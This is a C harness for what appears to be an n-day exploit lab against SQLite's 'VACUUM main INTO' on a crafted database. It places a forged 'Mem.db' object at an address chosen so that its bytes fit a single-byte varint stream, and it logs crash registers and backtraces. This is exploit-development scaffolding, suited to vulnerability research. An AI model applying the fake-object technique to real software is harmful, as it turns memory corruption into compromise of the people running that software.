/*
 * sim_i4.c - driver for the issue4-gen lab (Linux x86_64).
 *
 * Same input as BackupAgent2's compaction path: open the crafted database
 * READONLY, then run `VACUUM main INTO <out>` with the library defaults
 * (no PRAGMA).  Copied from agents/aop-0112/tools/sim_vac.c (itself a modified
 * copy of nday-0112-prims); adds:
 *   - nb_fake_area: a zero-filled .bss buffer at a fixed, -no-pie address used
 *     as the forged Mem.db (only pnBytesFreed at +0x320 is ever read);
 *   - nb_fake_db: a pointer inside nb_fake_area whose 8-byte little-endian
 *     address has every byte < 0x80 (so it can appear verbatim in the
 *     single-byte-varint stream written by Issue 4);
 *   - prints "NBI4 fake_db=<ptr>" at startup.
 *
 * usage: sim_i4 run <malformed.db> <out.db>
 *        sim_i4 query <db> <sql>
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <signal.h>
#include <ucontext.h>
#include <unistd.h>
#include <sys/mman.h>
#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000
#endif
#ifdef __x86_64__
#include <sys/ucontext.h>
#endif
#include <execinfo.h>
#include "sqlite3.h"

/* zero-filled .bss; large enough to always contain an address whose four
   low bytes are all < 0x80 (128 KiB spans at least two 64 KiB windows). */
unsigned char nb_fake_area[131072 + 4096];
unsigned char *nb_fake_db = 0;

static int addr_safe(const unsigned char *p) {
  uintptr_t a = (uintptr_t)p;
  int i;
  for (i = 0; i < 8; i++) {
    if (((a >> (8 * i)) & 0xFF) >= 0x80) return 0;
  }
  return 1;
}

static void nb_pick_fake_db(void) {
  size_t off;
  /* preferred: fixed low address 0x600000000000 (8-byte little-endian
     bytes: 00 00 00 00 00 60 00 00, all < 0x80, as needed by the plan) */
  void *fp = mmap((void *)0x600000000000ULL, 0x20000, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
  if (fp != MAP_FAILED && (uintptr_t)fp == 0x600000000000ULL) {
    nb_fake_db = (unsigned char *)fp;
    fprintf(stderr, "NBI4 fake_db=%p fake_area=mmap\n", (void *)nb_fake_db);
    return;
  }
  for (off = 0; off + 0x400 <= sizeof(nb_fake_area); off += 8) {
    if (addr_safe(nb_fake_area + off)) { nb_fake_db = nb_fake_area + off; break; }
  }
  if (!nb_fake_db) { fprintf(stderr, "NBI4: no safe fake_db address\n"); exit(9); }
  fprintf(stderr, "NBI4 fake_db=%p fake_area=%p\n", (void *)nb_fake_db, (void *)nb_fake_area);
}

static void nb_crash(int sig, siginfo_t *si, void *uc) {
  void *bt[24];
  int n = backtrace(bt, 24);
  ucontext_t *u = (ucontext_t *)uc;
  unsigned long rip = 0;
#ifdef __x86_64__
  rip = (unsigned long)u->uc_mcontext.gregs[REG_RIP];
#endif
  fprintf(stderr, "SIMSEGV sig=%d addr=%p rip=0x%lx\n", sig, si ? si->si_addr : 0, rip);
  backtrace_symbols_fd(bt, n, 2);
  _exit(128 + sig);
}

static void nb_install_crash(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_crash;
  sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0);
  sigaction(SIGBUS, &sa, 0);
  sigaction(SIGABRT, &sa, 0);
}

static int nb_row_cb(void *pArg, int nCol, char **azVal, char **azName) {
  int i;
  (void)azName;
  for (i = 0; i < nCol; i++) {
    fprintf(stdout, "%s%s", i ? "|" : "ROW ", azVal[i] ? azVal[i] : "NULL");
  }
  fprintf(stdout, "\n");
  (*(int *)pArg)++;
  return 0;
}

int main(int argc, char **argv) {
  nb_install_crash();
  nb_pick_fake_db();
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  if (argc >= 4 && strcmp(argv[1], "query") == 0) {
    rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
    if (rc != SQLITE_OK) {
      fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
              db ? sqlite3_errmsg(db) : "(no db)");
      return 2;
    }
    {
      int nb_rows = 0;
      rc = sqlite3_exec(db, argv[3], nb_row_cb, &nb_rows, &err);
      printf("query rc=%d extended=%d rows=%d err=%s\n", rc,
             sqlite3_extended_errcode(db), nb_rows, err ? err : "(none)");
    }
    sqlite3_free(err);
    sqlite3_close(db);
    return rc == SQLITE_OK ? 0 : 3;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out>   |   %s query <db> <sql>\n",
            argv[0], argv[0]);
    return 1;
  }
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  return rc == SQLITE_OK ? 0 : 3;
}
